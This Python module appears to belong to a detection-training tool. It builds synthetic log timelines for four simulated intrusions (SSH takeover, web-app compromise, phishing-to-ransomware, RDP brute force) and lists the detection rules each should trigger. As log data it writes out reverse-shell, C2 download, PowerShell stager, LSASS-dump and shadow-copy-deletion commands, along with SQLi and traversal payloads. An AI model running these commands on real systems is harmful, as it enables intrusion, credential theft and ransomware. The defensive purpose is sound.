"""Attack scenarios - complete, realistic intrusions written as log timelines.

Each scenario follows a kill chain and touches several log sources, so the
analyst has to pivot between web, SSH, process, Windows and network data to
reconstruct what happened - just like a real investigation.  Every scenario
documents the ATT&CK techniques it exercises; the test-suite asserts that
the bundled rules detect them.
"""

from __future__ import annotations

import base64
import random
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from typing import Callable, Dict, List

from . import formats as f
from .env import DOMAIN, TOP_PORTS, WINDOWS_HOSTS, Clock, ports


@dataclass
class Scenario:
    id: str
    title: str
    summary: str
    attacker_ips: List[str]
    techniques: List[str]
    expected_rules: List[str]
    duration_minutes: int
    build: Callable[[random.Random, datetime], List[f.RawLine]] = field(repr=False)

    def info(self) -> dict:
        return {"id": self.id, "title": self.title, "summary": self.summary,
                "attacker_ips": self.attacker_ips, "techniques": self.techniques,
                "expected_rules": self.expected_rules, "duration_minutes": self.duration_minutes}


# ---------------------------------------------------------------------------
# 1. Operation NIGHT OWL - SSH brute force -> Linux server takeover
# ---------------------------------------------------------------------------

NIGHT_OWL_IP = "203.0.113.45"
NIGHT_OWL_C2 = "198.51.100.23"


def night_owl(rng: random.Random, start: datetime) -> List[f.RawLine]:
    sid = "night_owl"
    out: List[f.RawLine] = []
    c = Clock(start, rng)
    ip, c2, host = NIGHT_OWL_IP, NIGHT_OWL_C2, "web01"

    # Recon: SYN scan against the firewall + IDS signature
    for dpt in rng.sample(TOP_PORTS, 22):
        t = c.tick(0.05, 0.4)
        if dpt in (22, 80, 443):
            continue
        out.append(f.syslog(t, host, "kernel",
                            f"[{rng.randint(10000, 99999)}.{rng.randint(100, 999)}] [UFW BLOCK] IN=eth0 OUT= MAC=00:16:3e:aa:bb:cc "
                            f"SRC={ip} DST=10.0.1.10 LEN=44 TOS=0x00 TTL=52 ID={rng.randint(1, 65000)} PROTO=TCP "
                            f"SPT={ports(rng)} DPT={dpt} WINDOW=1024 SYN URGP=0", scenario=sid))
    out.append(f.suricata(c.tick(), "alert", ip, ports(rng), "10.0.1.10", 22, scenario=sid,
                          alert={"signature": "ET SCAN Potential SSH Scan", "signature_id": 2001219,
                                 "severity": 2, "category": "Attempted Information Leak", "action": "allowed"}))

    # Brute force + spraying against sshd
    c.wait(rng.uniform(40, 90))
    users = ["root", "admin", "test", "ubuntu", "oracle", "postgres", "git", "jenkins", "deploy", "support"]
    for i in range(64):
        t = c.tick(1.5, 4.5)
        user = users[i % len(users)] if i < 40 else rng.choice(["root", "deploy", "admin"])
        pid = rng.randint(30000, 40000)
        if user in ("root", "deploy"):
            out.append(f.syslog(t, host, "sshd", f"Failed password for {user} from {ip} port {ports(rng)} ssh2", pid, sid))
        else:
            out.append(f.syslog(t, host, "sshd", f"Invalid user {user} from {ip} port {ports(rng)}", pid, sid))
            out.append(f.syslog(t, host, "sshd", f"Failed password for invalid user {user} from {ip} port {ports(rng)} ssh2", pid, sid))

    # Weak password guessed
    pid = rng.randint(30000, 40000)
    t = c.tick(2, 5)
    out.append(f.syslog(t, host, "sshd", f"Accepted password for deploy from {ip} port {ports(rng)} ssh2", pid, sid))
    out.append(f.syslog(c.tick(0.1, 0.3), host, "sshd",
                        "pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)", pid, sid))

    # Hands-on-keyboard discovery as "deploy"
    for argv in (["whoami"], ["id"], ["uname", "-a"], ["cat", "/etc/passwd"], ["sudo", "-l"],
                 ["ps", "aux"], ["netstat", "-tulpn"], ["w"]):
        out.append(f.execve(c.tick(2, 9), host, argv, scenario=sid))

    # Privilege escalation - deploy has sudo rights
    t = c.tick(5, 15)
    out.append(f.syslog(t, host, "sudo", "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash", scenario=sid))
    out.append(f.execve(c.tick(0.1, 0.4), host, ["/bin/bash"], scenario=sid))

    # Credential access
    out.append(f.execve(c.tick(4, 12), host, ["cat", "/etc/shadow"], scenario=sid))
    out.append(f.execve(c.tick(2, 6), host, ["cp", "/etc/shadow", "/tmp/.s"], scenario=sid))

    # Tool transfer
    out.append(f.execve(c.tick(10, 25), host, ["wget", "-q", f"http://{c2}/x/kworkerd", "-O", "/tmp/.kworkerd"], scenario=sid))
    out.append(f.suricata(c.tick(0.5, 1), "http", "10.0.1.10", ports(rng), c2, 80, scenario=sid,
                          http={"hostname": c2, "url": "/x/kworkerd", "http_method": "GET", "status": 200,
                                "http_user_agent": "Wget/1.21.4"}))
    out.append(f.execve(c.tick(1, 3), host, ["chmod", "+x", "/tmp/.kworkerd"], scenario=sid))

    # Persistence: backdoor account, SSH key, cron
    t = c.tick(20, 40)
    out.append(f.execve(t, host, ["useradd", "-m", "-s", "/bin/bash", "sysupdate"], scenario=sid))
    out.append(f.syslog(c.tick(0.1, 0.3), host, "useradd",
                        "new user: name=sysupdate, UID=1002, GID=1002, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1",
                        rng.randint(40000, 41000), sid))
    out.append(f.execve(c.tick(2, 5), host, ["usermod", "-aG", "sudo", "sysupdate"], scenario=sid))
    out.append(f.syslog(c.tick(0.1, 0.3), host, "usermod", "add 'sysupdate' to group 'sudo'", rng.randint(40000, 41000), sid))
    out.append(f.syslog(c.tick(0.1, 0.3), host, "usermod", "add 'sysupdate' to shadow group 'sudo'", rng.randint(40000, 41000), sid))
    out.append(f.execve(c.tick(5, 15), host,
                        ["bash", "-c", "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK0wmN/Cr3JXqmLw7k7Bkcm3ZvfZ attacker@kali' >> /root/.ssh/authorized_keys"],
                        scenario=sid))
    out.append(f.execve(c.tick(5, 15), host, ["crontab", "-e"], scenario=sid))
    out.append(f.syslog(c.tick(20, 40), host, "crontab", "(root) BEGIN EDIT (root)", rng.randint(41000, 42000), sid))
    out.append(f.syslog(c.tick(10, 20), host, "crontab", "(root) REPLACE (root)", rng.randint(41000, 42000), sid))
    out.append(f.syslog(c.tick(0.5, 1), host, "crontab", "(root) END EDIT (root)", rng.randint(41000, 42000), sid))

    # Impact: miner launched by cron
    miner = f"/tmp/.kworkerd -o stratum+tcp://pool.minexmr.example:4444 -u 44AFFq5kSiGBoZ --donate-level 1 -B"
    t = c.wait(60 - c.now.second + 0.2)
    out.append(f.syslog(t, host, "CRON", f"(root) CMD ({miner})", rng.randint(42000, 43000), sid))
    out.append(f.execve(c.tick(0.1, 0.3), host, miner.split(" "), scenario=sid))

    # Reverse shell to C2 + matching network flow
    out.append(f.execve(c.tick(30, 60), host, ["bash", "-c", f"bash -i >& /dev/tcp/{c2}/4444 0>&1"], scenario=sid))
    out.append(f.suricata(c.tick(0.2, 0.6), "flow", "10.0.1.10", ports(rng), c2, 4444, scenario=sid,
                          flow={"bytes_toserver": 18320, "bytes_toclient": 9211, "age": 340}))

    # Defense evasion
    out.append(f.execve(c.tick(60, 120), host, ["bash", "-c", "history -c && rm -f ~/.bash_history"], scenario=sid))
    out.append(f.execve(c.tick(2, 5), host, ["bash", "-c", "unset HISTFILE"], scenario=sid))
    return out


# ---------------------------------------------------------------------------
# 2. Operation GLASS DOOR - web application attack -> web shell -> exfiltration
# ---------------------------------------------------------------------------

GLASS_DOOR_IP = "198.51.100.77"


def glass_door(rng: random.Random, start: datetime) -> List[f.RawLine]:
    sid = "glass_door"
    out: List[f.RawLine] = []
    c = Clock(start, rng)
    ip = GLASS_DOOR_IP
    gobuster = "gobuster/3.6"
    sqlmap = "sqlmap/1.8.4#stable (https://sqlmap.org)"
    browser = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"

    # Content discovery
    words = ["admin", "backup", "old", "test", "dev", "api", "uploads", "images", "includes", "config",
             "phpmyadmin", "wp-admin", "server-status", "cgi-bin", "private", "db", "logs", "tmp", "panel",
             "dashboard", "beta", "staging", "secret", "hidden", "manager", "console", "install", "setup",
             "files", "data", "export", "download", "user", "users", "account"]
    for w in words:
        status = 301 if w in ("admin", "uploads", "images") else 404
        out.append(f.web_access(c.tick(0.05, 0.3), ip, "GET", f"/{w}", status, 162 if status == 404 else 0,
                                gobuster, scenario=sid))
    for path in ("/.env", "/.git/config", "/backup.sql", "/phpinfo.php", "/wp-config.php.bak"):
        out.append(f.web_access(c.tick(0.1, 0.5), ip, "GET", path, 404, 162, gobuster, scenario=sid))
    out.append(f.suricata(c.tick(), "alert", ip, ports(rng), "10.0.1.10", 80, scenario=sid,
                          alert={"signature": "ET SCAN Possible Gobuster Directory Bruteforce", "signature_id": 2035060,
                                 "severity": 2, "category": "Web Application Attack", "action": "allowed"}))

    # SQL injection with sqlmap
    c.wait(rng.uniform(60, 120))
    payloads = [
        "1'", "1 AND 1=1", "1' AND '1'='1", "1' ORDER BY 1-- -", "1' ORDER BY 6-- -",
        "1' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
        "1' UNION ALL SELECT NULL,CONCAT(0x71,table_name,0x71),NULL,NULL,NULL FROM information_schema.tables-- -",
        "1' UNION ALL SELECT NULL,CONCAT(username,0x3a,password),NULL,NULL,NULL FROM users-- -",
        "1' AND SLEEP(5)-- -", "1' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -",
    ]
    from urllib.parse import quote
    for p in payloads * 2:
        status = 500 if p.endswith("'") else 200
        out.append(f.web_access(c.tick(0.3, 1.5), ip, "GET", f"/products.php?id={quote(p)}", status,
                                rng.randint(300, 9000), sqlmap, scenario=sid))
    out.append(f.suricata(c.tick(), "alert", ip, ports(rng), "10.0.1.10", 80, scenario=sid,
                          alert={"signature": "ET WEB_SERVER SQL Injection Select Sleep Time Delay", "signature_id": 2017808,
                                 "severity": 1, "category": "Web Application Attack", "action": "allowed"}))

    # Path traversal / LFI and XSS probing
    for p in ("../../../../etc/passwd", "....//....//....//etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"):
        out.append(f.web_access(c.tick(1, 4), ip, "GET", f"/download.php?file={p}", 200, 1834, browser, scenario=sid))
    out.append(f.web_access(c.tick(2, 6), ip, "GET", "/search.php?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
                            200, 5120, browser, scenario=sid))
    out.append(f.web_access(c.tick(2, 6), ip, "GET", "/tools/ping.php?host=127.0.0.1%3Bid", 200, 410, browser, scenario=sid))

    # Admin login brute force with the dumped user list, then success
    c.wait(rng.uniform(60, 180))
    for _ in range(34):
        out.append(f.web_access(c.tick(0.4, 2.0), ip, "POST", "/admin/login.php", 401, 1290, browser, scenario=sid))
    out.append(f.web_access(c.tick(0.4, 2.0), ip, "POST", "/admin/login.php", 302, 0, browser, scenario=sid))
    out.append(f.web_access(c.tick(0.5, 1.5), ip, "GET", "/admin/dashboard.php", 200, 15320, browser, user="admin", scenario=sid))

    # Web shell upload + use
    out.append(f.web_access(c.tick(20, 60), ip, "POST", "/admin/upload.php", 200, 512, browser, user="admin", scenario=sid))
    shell = "/uploads/img_2041.php"
    for cmd, argv in (("id", ["sh", "-c", "id"]), ("whoami", ["sh", "-c", "whoami"]),
                      ("uname+-a", ["sh", "-c", "uname -a"]),
                      ("cat+/var/www/shop/config.php", ["sh", "-c", "cat /var/www/shop/config.php"]),
                      ("mysqldump+-u+shop+-pS3cr3t+shop+>+/tmp/shop.sql",
                       ["sh", "-c", "mysqldump -u shop -p****** shop > /tmp/shop.sql"]),
                      ("tar+czf+/tmp/s.tgz+/tmp/shop.sql", ["sh", "-c", "tar czf /tmp/s.tgz /tmp/shop.sql"])):
        t = c.tick(5, 30)
        out.append(f.web_access(t, ip, "GET", f"{shell}?cmd={cmd}", 200, rng.randint(40, 4000), browser, scenario=sid))
        out.append(f.execve(t + timedelta(milliseconds=40), "web01", argv, scenario=sid))

    # Exfiltration of the dump over HTTPS
    t = c.tick(30, 90)
    out.append(f.suricata(t, "flow", "10.0.1.10", ports(rng), ip, 443, scenario=sid, app_proto="tls",
                          flow={"bytes_toserver": 84_211_904, "bytes_toclient": 41_220, "age": 96}))
    return out


# ---------------------------------------------------------------------------
# 3. Operation BLACK LEDGER - phishing macro -> domain compromise -> ransomware
# ---------------------------------------------------------------------------

BLACK_LEDGER_C2 = "203.0.113.99"


def _ps_enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def black_ledger(rng: random.Random, start: datetime) -> List[f.RawLine]:
    sid = "black_ledger"
    out: List[f.RawLine] = []
    c = Clock(start, rng)
    ws, user, ws_ip = "WS-ANNA", "anna.svobodova", WINDOWS_HOSTS["WS-ANNA"].ip
    c2 = BLACK_LEDGER_C2
    sysmon = f.SYSMON
    u = f"{DOMAIN}\\{user}"

    def proc(t, host, image, cmd, parent, parent_cmd="", usr=u, integrity="Medium"):
        out.append(f.windows(t, host, 1, {
            "Image": image, "CommandLine": cmd, "ParentImage": parent, "ParentCommandLine": parent_cmd,
            "User": usr, "ProcessId": str(rng.randint(1000, 20000)), "IntegrityLevel": integrity,
            "Hashes": "SHA256=" + "".join(rng.choice("0123456789ABCDEF") for _ in range(64))},
            channel=sysmon, scenario=sid))

    # Initial access: macro document from a phishing mail
    word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    proc(c.tick(), ws, word, rf'"WINWORD.EXE" /n "C:\Users\{user}\Downloads\Faktura_2026-1187.docm"',
         r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE")
    stage1 = f"IEX (New-Object Net.WebClient).DownloadString('http://{c2}/a.ps1')"
    proc(c.tick(3, 8), ws, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
         f"powershell.exe -NoP -W Hidden -enc {_ps_enc(stage1)}", word)
    out.append(f.windows(c.tick(0.5, 1), ws, 4104, {"ScriptBlockText": stage1, "Path": ""},
                         channel="Microsoft-Windows-PowerShell/Operational", scenario=sid))
    out.append(f.windows(c.tick(0.5, 1), ws, 3, {
        "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "User": u,
        "SourceIp": ws_ip, "SourcePort": str(ports(rng)), "DestinationIp": c2, "DestinationPort": "80",
        "Protocol": "tcp", "Initiated": "true"}, channel=sysmon, scenario=sid))
    proc(c.tick(5, 15), ws, r"C:\Windows\System32\certutil.exe",
         rf"certutil.exe -urlcache -split -f http://{c2}/update.bin C:\Users\Public\svchost.exe",
         r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    proc(c.tick(2, 5), ws, r"C:\Users\Public\svchost.exe", r"C:\Users\Public\svchost.exe",
         r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    out.append(f.suricata(c.tick(1, 2), "alert", ws_ip, ports(rng), c2, 443, scenario=sid,
                          alert={"signature": "ET MALWARE Cobalt Strike Beacon Observed", "signature_id": 2027082,
                                 "severity": 1, "category": "A Network Trojan was detected", "action": "allowed"}))

    # C2 over DNS (tunneling) in parallel with beacons
    for _ in range(6):
        label = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(52))
        out.append(f.windows(c.tick(10, 40), ws, 22, {
            "QueryName": f"{label}.cdn-update-check.example", "QueryStatus": "0",
            "Image": r"C:\Users\Public\svchost.exe", "User": u}, channel=sysmon, scenario=sid))

    # Persistence via scheduled task
    proc(c.tick(30, 60), ws, r"C:\Windows\System32\schtasks.exe",
         r'schtasks.exe /create /tn "OneDrive Standalone Update" /tr "powershell.exe -w hidden -f C:\Users\Public\u.ps1" /sc onlogon /rl highest',
         r"C:\Users\Public\svchost.exe")

    # Discovery
    beacon = r"C:\Users\Public\svchost.exe"
    for cmd in ("whoami /all", 'net group "Domain Admins" /domain', "nltest /dclist:acme.local",
                "net localgroup administrators", "systeminfo", "ipconfig /all"):
        proc(c.tick(5, 25), ws, r"C:\Windows\System32\cmd.exe", f"cmd.exe /c {cmd}", beacon)

    # Credential dumping (LSASS via comsvcs.dll)
    t = c.tick(60, 120)
    proc(t, ws, r"C:\Windows\System32\rundll32.exe",
         r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\Public\lsass.dmp full",
         beacon, integrity="High", usr="NT AUTHORITY\\SYSTEM")
    out.append(f.windows(c.tick(0.1, 0.3), ws, 10, {
        "SourceImage": r"C:\Windows\System32\rundll32.exe", "TargetImage": r"C:\Windows\System32\lsass.exe",
        "GrantedAccess": "0x1FFFFF", "SourceUser": "NT AUTHORITY\\SYSTEM"}, channel=sysmon, scenario=sid))

    # Lateral movement: password guessing against the file server, then success
    c.wait(rng.uniform(60, 120))
    for _ in range(14):
        out.append(f.windows(c.tick(0.5, 2.5), "FS01", 4625, {
            "TargetUserName": "administrator", "TargetDomainName": DOMAIN, "LogonType": "3",
            "IpAddress": ws_ip, "IpPort": str(ports(rng)), "WorkstationName": ws,
            "Status": "0xC000006D", "SubStatus": "0xC000006A"}, scenario=sid))
    out.append(f.windows(c.tick(1, 3), "FS01", 4624, {
        "TargetUserName": "administrator", "TargetDomainName": DOMAIN, "LogonType": "3",
        "IpAddress": ws_ip, "IpPort": str(ports(rng)), "WorkstationName": ws,
        "AuthenticationPackageName": "NTLM"}, scenario=sid))
    out.append(f.windows(c.tick(2, 5), "FS01", 7045, {
        "ServiceName": "PSEXESVC", "ImagePath": r"%SystemRoot%\PSEXESVC.exe", "ServiceType": "user mode service",
        "StartType": "demand start", "AccountName": "LocalSystem"}, channel="System", scenario=sid))
    out.append(f.windows(c.tick(2, 5), "FS01", 7045, {
        "ServiceName": "WinDefUpd", "ImagePath": r"cmd.exe /c C:\Windows\Temp\r.exe", "ServiceType": "user mode service",
        "StartType": "auto start", "AccountName": "LocalSystem"}, channel="System", scenario=sid))

    # Domain persistence: rogue admin account on the DC
    out.append(f.windows(c.tick(30, 60), "DC01", 4720, {
        "TargetUserName": "helpdesk_tmp", "TargetDomainName": DOMAIN, "SubjectUserName": "administrator",
        "SubjectDomainName": DOMAIN}, scenario=sid))
    out.append(f.windows(c.tick(2, 6), "DC01", 4728, {
        "TargetUserName": "Domain Admins", "MemberName": f"CN=helpdesk_tmp,CN=Users,DC=acme,DC=local",
        "SubjectUserName": "administrator", "SubjectDomainName": DOMAIN}, scenario=sid))

    # Impact on the file server
    adm = f"{DOMAIN}\\administrator"
    payload = r"C:\Windows\Temp\r.exe"
    t = c.tick(120, 240)
    proc(t, "FS01", r"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", payload,
         usr=adm, integrity="High")
    proc(c.tick(1, 3), "FS01", r"C:\Windows\System32\bcdedit.exe", "bcdedit /set {default} recoveryenabled no",
         payload, usr=adm, integrity="High")
    for folder in ("finance", "hr", "sales", "management", "public"):
        out.append(f.windows(c.tick(1, 6), "FS01", 11, {
            "Image": payload, "TargetFilename": rf"D:\Shares\{folder}\README_DECRYPT.txt", "User": adm},
            channel=sysmon, scenario=sid))
    proc(c.tick(5, 15), "FS01", r"C:\Windows\System32\wevtutil.exe", "wevtutil cl Security", payload,
         usr=adm, integrity="High")
    out.append(f.windows(c.tick(0.2, 0.5), "FS01", 1102, {"SubjectUserName": "administrator",
                                                          "SubjectDomainName": DOMAIN}, scenario=sid))
    return out


# ---------------------------------------------------------------------------
# 4. Operation OPEN DOOR - internet exposed RDP brute forced
# ---------------------------------------------------------------------------

OPEN_DOOR_IP = "203.0.113.200"


def open_door(rng: random.Random, start: datetime) -> List[f.RawLine]:
    sid = "open_door"
    out: List[f.RawLine] = []
    c = Clock(start, rng)
    ip = OPEN_DOOR_IP
    for i in range(26):
        user = ["administrator", "admin", "scanner", "backup", "svc_backup"][i % 5]
        out.append(f.windows(c.tick(1, 6), "FS01", 4625, {
            "TargetUserName": user, "TargetDomainName": DOMAIN, "LogonType": "10", "IpAddress": ip,
            "IpPort": str(ports(rng)), "Status": "0xC000006D"}, scenario=sid))
    out.append(f.windows(c.tick(1, 6), "FS01", 4740, {"TargetUserName": "administrator",
                                                       "SubjectUserName": "FS01$"}, scenario=sid))
    out.append(f.windows(c.tick(10, 30), "FS01", 4624, {
        "TargetUserName": "svc_backup", "TargetDomainName": DOMAIN, "LogonType": "10", "IpAddress": ip,
        "IpPort": str(ports(rng)), "AuthenticationPackageName": "Negotiate"}, scenario=sid))
    out.append(f.windows(c.tick(60, 120), "FS01", 4732, {
        "TargetUserName": "Administrators", "MemberName": "svc_backup", "SubjectUserName": "svc_backup"},
        scenario=sid))
    return out


SCENARIOS: Dict[str, Scenario] = {s.id: s for s in [
    Scenario(
        id="night_owl", title="Operation Night Owl",
        summary="Internet scan and SSH brute force against the public web server, weak password guessed, "
                "root obtained via sudo, backdoor account + SSH key + cron persistence, crypto-miner and "
                "reverse shell to C2, history wiped.",
        attacker_ips=[NIGHT_OWL_IP, NIGHT_OWL_C2],
        techniques=["T1046", "T1110.001", "T1110.003", "T1078", "T1082", "T1548.003", "T1003.008", "T1105",
                    "T1136.001", "T1098", "T1098.004", "T1053.003", "T1496", "T1059.004", "T1571", "T1070.003"],
        expected_rules=["port_scan", "ssh_bruteforce", "ssh_password_spraying", "ssh_bruteforce_success",
                        "linux_discovery_burst", "sudo_root_shell", "shadow_file_access", "download_to_tmp",
                        "linux_user_created", "linux_privileged_group_add", "ssh_authorized_keys",
                        "crontab_modified", "cron_suspicious_command", "cryptominer", "reverse_shell",
                        "c2_port_connection", "linux_log_tampering", "suricata_medium_severity"],
        duration_minutes=40, build=night_owl),
    Scenario(
        id="glass_door", title="Operation Glass Door",
        summary="Directory brute force and sensitive file probing, SQL injection with sqlmap, path traversal, "
                "admin panel brute force, web shell upload, database dump and exfiltration over HTTPS.",
        attacker_ips=[GLASS_DOOR_IP],
        techniques=["T1595.003", "T1595.002", "T1190", "T1110", "T1505.003", "T1005", "T1560.001", "T1048"],
        expected_rules=["web_directory_bruteforce", "web_scanner_user_agent", "web_sensitive_file_probe",
                        "web_sqli", "web_path_traversal", "web_xss", "web_command_injection",
                        "web_login_bruteforce", "web_shell", "large_outbound_transfer", "suricata_high_severity",
                        "suricata_medium_severity"],
        duration_minutes=35, build=glass_door),
    Scenario(
        id="black_ledger", title="Operation Black Ledger",
        summary="Phishing macro on a finance workstation, encoded PowerShell stager and certutil download, "
                "Cobalt Strike-like beacon with DNS tunneling, discovery, LSASS dump, lateral movement to the "
                "file server, rogue Domain Admin, shadow copy deletion, ransom notes and log clearing.",
        attacker_ips=[BLACK_LEDGER_C2],
        techniques=["T1566.001", "T1204", "T1059.001", "T1027.010", "T1105", "T1071.004", "T1053.005",
                    "T1087", "T1082", "T1003.001", "T1110", "T1021.002", "T1543.003", "T1136.001", "T1098",
                    "T1490", "T1486", "T1070.001"],
        expected_rules=["win_office_spawn_shell", "win_encoded_powershell", "win_lolbin_download",
                        "suricata_high_severity", "dns_tunneling", "win_suspicious_scheduled_task",
                        "win_discovery_burst", "win_credential_dumping", "win_bruteforce", "win_bruteforce_success",
                        "win_suspicious_service", "win_user_created", "win_admin_group_add",
                        "win_shadow_copy_delete", "win_ransom_note", "win_audit_log_cleared"],
        duration_minutes=45, build=black_ledger),
    Scenario(
        id="open_door", title="Operation Open Door",
        summary="RDP exposed to the internet is brute forced, an account is locked out, a weak service account "
                "password is guessed and the account is added to local Administrators.",
        attacker_ips=[OPEN_DOOR_IP],
        techniques=["T1133", "T1110.001", "T1078", "T1021.001", "T1098"],
        expected_rules=["win_bruteforce", "win_account_lockout", "win_bruteforce_success", "win_rdp_external",
                        "win_admin_group_add"],
        duration_minutes=15, build=open_door),
]}
